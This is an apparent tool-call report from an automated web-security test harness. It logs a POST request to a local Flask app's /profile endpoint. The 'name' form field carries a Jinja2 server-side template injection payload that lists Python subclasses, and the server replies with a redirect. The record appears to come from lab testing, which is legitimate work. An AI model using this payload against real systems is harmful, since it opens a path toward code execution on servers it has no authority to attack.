# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-4
- **Identifier**: test_jinja2_conditional_500_pr
- **Call ID**: 3ELDI3llpquRHQHCmLpqhXC3W3L

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={{''.__class__.__mro__[1].__subclasses__()}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (489 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 170

name=%7B%7B%27%27.__class__.__mro__%5B1%5D.__subclasses__%28%29%7D%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 188ns, connect: 184.737µs, server: 15.915141ms, total: 27.006616ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:489] saved to /home/djx/yakit-projects/temp/http-request-3077705178.txt
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-2952237318.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:14:32 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
